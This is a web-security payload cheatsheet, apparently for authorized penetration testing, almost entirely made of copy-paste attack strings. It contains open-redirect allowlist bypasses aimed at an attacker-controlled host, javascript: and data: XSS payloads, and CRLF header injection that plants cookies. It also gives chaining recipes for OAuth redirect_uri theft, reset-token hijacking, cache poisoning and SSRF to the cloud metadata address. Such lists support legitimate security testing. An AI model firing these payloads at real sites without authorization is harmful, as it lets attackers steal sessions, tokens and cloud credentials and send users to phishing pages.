# Payloads & Cheatsheet

Copy-paste library. Replace `‹HOST›` with **your** collaborator host (own infra) and
`trusted.com` with the target's allowed/whitelisted host. These are for authorized testing
only; verify the browser's **final origin**, not just a reflection. Legend: `‹…›` · `⚑`.

> Workflow: pick the block that matches the validator (`04`), paste through `qsreplace`
> (`07`), fire, grep the `Location`/DOM for ‹HOST›. Start with the "no allowlist" block.

---

## Detection canaries

```
https://‹HOST›/
https://‹HOST›
//‹HOST›
‹HOST›
javascript:console.log(document.domain)
/%0D%0ASet-Cookie:canary=1
```

---

## No host allowlist — scheme / slash / backslash

```
//‹HOST›
///‹HOST›
////‹HOST›
/\‹HOST›
\/\/‹HOST›
\\‹HOST›
\/‹HOST›
//\‹HOST›
/\/\‹HOST›
\/\/‹HOST›
/\\\‹HOST›
\\\/‹HOST›
/\/‹HOST›
\/\‹HOST›
//\‹HOST›
\\/‹HOST›
/\\‹HOST›
\//‹HOST›
/\‹HOST›
\/‹HOST›
https:‹HOST›
https:/‹HOST›
https:\‹HOST›
https:\\‹HOST›
https:\\\‹HOST›
https:/\‹HOST›
https:\/‹HOST›
http:‹HOST›
http:/‹HOST›
http:\‹HOST›
```

## Leading / embedded control chars

```
%09//‹HOST›
%0a//‹HOST›
%0d//‹HOST›
%0d%0a//‹HOST›
%20https://‹HOST›
%00https://‹HOST›
%01https://‹HOST›
%08https://‹HOST›
%1Fhttps://‹HOST›
h%09ttps://‹HOST›
h%0attps://‹HOST›
h%0dttps://‹HOST›
https%09://‹HOST›
https%0a://‹HOST›
https%0d://‹HOST›
%09https%09://‹HOST›
/%09/‹HOST›
/%0a/‹HOST›
/%0d/‹HOST›
/%0d%0a/‹HOST›
\%09\‹HOST›
\%0a\‹HOST›
\%0d\‹HOST›
```

## Encoded slashes / backslashes / @

```
/%2f‹HOST›
%2f%2f‹HOST›
/%2F/‹HOST›
%2F%2F‹HOST›
/%5c‹HOST›
%5c%5c‹HOST›
/%5C‹HOST›
%252f%252f‹HOST›
%255c%255c‹HOST›
%25252f%25252f‹HOST›
%2540‹HOST›
```

---

## Whitelisted domain as PREFIX (startsWith / contains)

```
https://trusted.com.‹HOST›/
https://trusted.com-‹HOST›/
https://trusted.com_‹HOST›/
https://trusted.com‹HOST›/
https://trusted.com.evil.‹HOST›/
https://trusted.company/
https://trusted.com.mx/
https://trusted.com@‹HOST›/
https://trusted.com:pass@‹HOST›/
https://trusted.com@‹HOST›@trusted.com/
https://trusted.com\@‹HOST›/
https://trusted.com%40‹HOST›/
https://trusted.com%5c%40‹HOST›/
https://trusted.com;%40‹HOST›/
https://trusted.com%26%40‹HOST›/
https://trusted.com%26anything%40‹HOST›/
https://trusted.com%23%40‹HOST›/
https://trusted.com%5B%40‹HOST›/
https://trusted.com:443%23\%40‹HOST›/
https://trusted.com?%40‹HOST›/
https://trusted.com:80@‹HOST›/
https://trusted.com;@‹HOST›/
https://trusted.com%20%26%40‹HOST›%23%20%40trusted.com/
```

## Whitelisted domain as SUFFIX (endsWith / contains)

```
https://evil-trusted.com/
https://eviltrusted.com/
https://evil_trusted.com/
https://x.evil-trusted.com/
https://‹HOST›/trusted.com
https://‹HOST›/trusted.com/login
https://‹HOST›?trusted.com
https://‹HOST›/?x=trusted.com
https://‹HOST›#trusted.com
https://‹HOST›#.trusted.com
https://‹HOST›%00trusted.com/
https://‹HOST›%20trusted.com/
https://‹HOST›%09trusted.com/
https://‹HOST›%0a trusted.com/
https://‹HOST›%0d%0atrusted.com/
https://‹HOST›%0d%0a%40trusted.com/
https://‹HOST›\trusted.com/
https://‹HOST›\\trusted.com/
https://‹HOST›\.trusted.com/
https://‹HOST›%40trusted.com/
https://‹HOST›%23trusted.com/
https://‹HOST›%23%40trusted.com/
https://‹HOST›%3Ftrusted.com/
https://‹HOST›%26trusted.com/
https://‹HOST›%26%40trusted.com/
https://‹HOST›;https://trusted.com/
```

## Path-locked (host fixed, control the path)

```
https://trusted.com/allowed/../admin
https://trusted.com/allowed/..\admin
https://trusted.com/allowed/..;/admin
https://trusted.com/allowed/....//admin
https://trusted.com/allowed/..%2fadmin
https://trusted.com/allowed/..%5cadmin
https://trusted.com/allowed/%2e%2e%2fadmin
https://trusted.com/allowed/..%252fadmin
https://trusted.com/allowed/../admin%00
https://trusted.com/redirect?url=https://‹HOST›/
https://trusted.com/out?u=https://‹HOST›/
```

---

## Unicode & normalization

Alternate dots (become a real label boundary → turns your label into a domain):
```
https://trusted.com%E3%80%82‹HOST›/
https://example%EF%BC%8Ecom/
https://example%E2%80%A4com/
https://example%EF%BD%A1com/
https://example%CB%99com/
https://example%E2%80%A7com/
https://example%EF%B9%92com/
```
Alternate separators:
```
# @  :
https://trusted.com%EF%BC%A0‹HOST›/
https://trusted.com%EF%B9%AB‹HOST›/
https://trusted.com%EF%BC%9A‹HOST›/
# #  &
https://‹HOST›%EF%BC%83trusted.com/
https://‹HOST›%EF%BC%86trusted.com/
# /  \
https://‹HOST›%E2%88%95trusted.com/
https://‹HOST›%EF%BC%8F‹HOST›/
https://‹HOST›%EF%BC%BC‹HOST›/
```
Invisible / zero-width / soft-hyphen (break keyword or host match):
```
https://%E2%80%8B‹HOST›/
https://%E2%81%A0‹HOST›/
https://%C2%AD‹HOST›/
https://trus%C2%ADted.com@‹HOST›/
```
Alternate spaces (scheme-prefix trim):
```
%C2%A0https://‹HOST›/
%E2%80%80https://‹HOST›/
%E3%80%80https://‹HOST›/
```
Whole-host encode / IDN:
```
https://%65%78%61%6d%70%6c%65%2e%63%6f%6d
https://xn--‹punycode-of-lookalike›/
```

## Browser-specific authority quirks

```
https://trusted.com.-.‹HOST›/
https://trusted.com._.‹HOST›/
https://trusted.com.;.‹HOST›/      # Safari
https://trusted.com.,.‹HOST›/      # Safari
https://trusted.com.+.‹HOST›/      # Mozilla
https://trusted.com.$.‹HOST›/      # Mozilla
```

---

## `javascript:` / `data:` → XSS (DOM / href / meta sinks)

```
javascript:alert(document.domain)
JaVaScRiPt:alert(1)
javascript:alert(1)//
jav%09ascript:alert(1)
jav%0aascript:alert(1)
jav%0dascript:alert(1)
ja%20vascri%20pt:alert(1)
%01jA%0Ava%09scr%09ipT%0D:alert(document.domain)
%0AjAva%0d%0ascr%09ipT%0d%0a:alert(1)
javascript://%0aalert(document.domain)
javascript://comment%0aalert(1)
javascript://%250aalert(1)
javascript://https://trusted.com%0aalert(1)
//javascript:alert(1)
/\javascript:alert(1)
\\javascript:alert(1)
/%0A/javascript:alert(1)
/%09/javascript:alert(1)
%0D%0A//javascript:alert(1)
data:text/html,<script>alert(document.domain)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+
vbscript:msgbox(1)
```

---

## CRLF → Location / header injection

```
%0d%0aLocation:https://‹HOST›/
%0d%0aRefresh:0;url=https://‹HOST›/
%0aLocation:https://‹HOST›/
%0d%0aSet-Cookie:session=‹attacker›%0d%0aLocation:https://‹HOST›/
%E5%98%8A%E5%98%8DLocation:https://‹HOST›/
%250d%250aLocation:https://‹HOST›/
```

## Parameter pollution

```
?next=https://trusted.com&next=https://‹HOST›
?next=https://trusted.com%26next=https://‹HOST›
?url=https://‹HOST›&url=https://trusted.com
```

## Chain entry points

```
# OAuth: redirect_uri direct / nested
?redirect_uri=https://‹HOST›/cb
?redirect_uri=https://trusted.com/redirect?url=https://‹HOST›/
# SSRF via trusted-host redirect
?image_url=https://trusted.com/redirect?url=http://169.254.169.254/latest/meta-data/
# reset/verify token hijack
/reset-password?token=‹SECRET›&next=//‹HOST›/
# cache poisoning
X-Forwarded-Host: ‹HOST›
```

⚑ `%0a trusted.com` keeps the literal space in some lists — remove it unless you are
specifically testing a space-tolerant parser. Always re-verify any list entry in a real
browser: a payload that passes validation but re-resolves to `trusted.com` is a non-bug.
